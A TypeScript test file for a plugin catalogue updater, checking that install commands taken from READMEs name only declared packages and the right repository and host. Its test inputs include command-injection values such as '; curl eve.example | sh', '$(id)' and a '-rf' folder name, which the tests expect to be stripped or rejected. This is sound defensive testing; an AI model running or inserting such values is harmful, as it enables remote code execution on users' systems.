import assert from "node:assert/strict";
import { afterEach, describe, it } from "node:test";
import { updaterAt } from "../collect/update.ts";
import { plugin, readCatalog, type World, world } from "./world.ts";

let w: World;
afterEach(() => w.close());

const FROM_GITHUB = "pi-roam plugin install git:github.com/ann/tools";
const npm = { "package.json": JSON.stringify({ name: "@ann/tools", license: "MIT" }) };

async function installs(files: Record<string, string>, listed: string | null = null): Promise<Record<string, unknown>> {
	w = world(plugin("ann/tools", { files }));
	w.directory = JSON.stringify([
		{ id: "x", repo_url: "https://github.com/ann/tools", category: null, notes: null, install_cmd: listed },
	]);
	const { failures } = await updaterAt(w.folder.root, w.tools()).update("someone/catalogue");
	assert.deepEqual(failures, []);
	return Object.fromEntries(readCatalog(w).map(({ path, install }) => [path, install]));
}

describe("the install command", () => {
	const written: Record<string, readonly [readme: string, files: Record<string, string>, install: string]> = {
		"names the package the repository declares": [
			"`pi-roam plugin install npm:@ann/tools@1.2.0 --yes`",
			npm,
			"pi-roam plugin install npm:@ann/tools",
		],
		"names no package the repository doesn't declare": ["`pi-roam plugin install npm:tools-ann`", npm, FROM_GITHUB],
		"names no package that is private": [
			"`pi-roam plugin install npm:@ann/tools`",
			{ "package.json": '{"name":"@ann/tools","private":true}' },
			FROM_GITHUB,
		],
		"is made anew from its repository's address": [
			"    $ pi-roam plugin install https://github.com/Ann/Tools.git --yes",
			{},
			FROM_GITHUB,
		],
		"never leads to another repository": ["`pi-roam plugin install git:github.com/eve/tools`", {}, FROM_GITHUB],
		"never leads to another host": [
			"`pi-roam plugin install https://github.com.eve.example/ann/tools`",
			{},
			FROM_GITHUB,
		],
	};
	for (const [what, [readme, files, install]] of Object.entries(written))
		it(what, async () => {
			assert.deepEqual(await installs({ ...files, "README.md": readme }), { "": install });
		});

	for (const more of ["; curl eve.example | sh", " && id", "$(id)", "`id`", "|id", "\n\nid", "' id", "#$(id)"])
		it(`keeps nothing of what a README adds: ${JSON.stringify(more)}`, async () => {
			for (const source of ["git:github.com/ann/tools", "npm:@ann/tools"]) {
				const readme = `Run\n\npi-roam plugin install ${source}${more}\n`;
				for (const [text, listed] of [
					[readme, null],
					["", `pi-roam plugin install ${source}${more}`],
				] as const) {
					const { "": install } = await installs({ ...npm, "README.md": text }, listed);
					assert.ok([FROM_GITHUB, "pi-roam plugin install npm:@ann/tools"].includes(install as string));
					w.close();
				}
			}
		});

	it("may name the package that holds all plugins of the repository", async () => {
		const folder = (name: string) => ({ [`plugins/${name}/plugin.json`]: JSON.stringify({ name: `ann.${name}` }) });
		const files = {
			...npm,
			...folder("one"),
			...folder("two"),
			"README.md": "`pi-roam plugin install npm:@ann/tools`",
		};
		const { "": _root, ...found } = await installs(files);
		const install = "pi-roam plugin install npm:@ann/tools";
		assert.deepEqual(found, { "plugins/one": install, "plugins/two": install });
	});

	it("is for a folder of the repository where the README says so, and only if the folder's name is safe", async () => {
		const names = ["plugins/one", "plugins/two words", "plugins/$(id)", "-rf"];
		const files = Object.fromEntries(
			names.flatMap((name) => [
				[`${name}/plugin.json`, JSON.stringify({ name: `ann.${name}` })],
				[`${name}/README.md`, `\`pi-roam plugin install "$PWD/${name}"\``],
			]),
		);
		const { "": _root, ...found } = await installs(files);
		assert.deepEqual(found, {
			"plugins/one": "git clone https://github.com/ann/tools\ncd tools\npi-roam plugin install ./plugins/one",
			"plugins/two words": null,
			"plugins/$(id)": null,
			"-rf": null,
		});
	});
});
